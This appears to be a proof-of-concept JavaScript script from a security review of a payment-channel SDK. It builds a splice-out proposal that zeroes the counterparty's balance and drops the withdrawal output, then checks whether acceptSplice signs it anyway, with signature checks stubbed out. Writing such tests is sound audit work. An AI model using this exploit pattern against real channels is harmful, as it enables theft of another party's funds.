const path = '/Users/peter.cheek/Downloads/CRYSTAL_LABS/TOTEM/totem-sdk/packages/omnia-splice/dist/cjs/index.js';
const { buildSpliceTx, acceptSplice } = require(path);

const CHAN_ADDR = '0x' + 'cc'.repeat(32);
const ch = {
  status: 'quiesced',
  channelId: '0xchannel1',
  fundingAddress: CHAN_ADDR,
  fundingScript: 'RETURN TRUE',
  tokenId: '0x00',
  tokenScale: 0,
  totalValue: 1000n,
  balances: { alice: 600n, bob: 400n },
  parties: [{ partyId: 'alice', publicKeyDigest: 'aa'.repeat(32) }, { partyId: 'bob', publicKeyDigest: 'bb'.repeat(32) }],
  currentSequence: 5,
  pendingHTLCs: [],
  stateLog: [],
};

const params = {
  type: 'splice_out',
  newTotalValue: 800n,
  newBalances: { alice: 800n, bob: 0n },   // victim (bob) entitlement zeroed
  withdrawAmount: 200n,
  withdrawAddress: '',                      // withdrawal output silently dropped
};

const draft = buildSpliceTx(ch, params);
const proposal = {
  spliceId: '0xsplice1',
  channelId: ch.channelId,
  params,
  spliceTxHex: '00',
  spliceTxDraft: draft,
  proposerPublicKeyDigest: 'aa'.repeat(32), // alice
  proposerSignature: new Uint8Array([1, 2, 3]),
  proposerReservationId: 'r1',
  proposerSigningIndices: { addressIndex: 0, l1: 0, l2: 0 },
  proposedAt: Date.now(),
};

const leaseProvider = {
  signer: {
    publicKeyDigest: 'bb'.repeat(32),
    async sign() { return new Uint8Array([9, 9, 9]); },
  },
  wotsLease: {
    async reserveKeyUse() { return { reservationId: 'acc1', indices: { addressIndex: 0, l1: 0, l2: 1 } }; },
    async commitKeyUse() {},
    async burnReservation() {},
  },
};

acceptSplice(ch, proposal, leaseProvider, { verifySignature: () => true })
  .then((acc) => {
    console.log('acceptSplice ACCEPTED the proposal.');
    console.log('  outputs:', draft.outputs.map(o => `${o.address.slice(0, 6)}…:${o.amount}`));
    console.log('  withdrawal output present:', draft.outputs.some(o => o.address === params.withdrawAddress));
    console.log('  acceptor signature produced for splice', acc.spliceId, 'len', acc.acceptorSignature.length);
  })
  .catch((e) => console.log('acceptSplice REJECTED:', e.message));
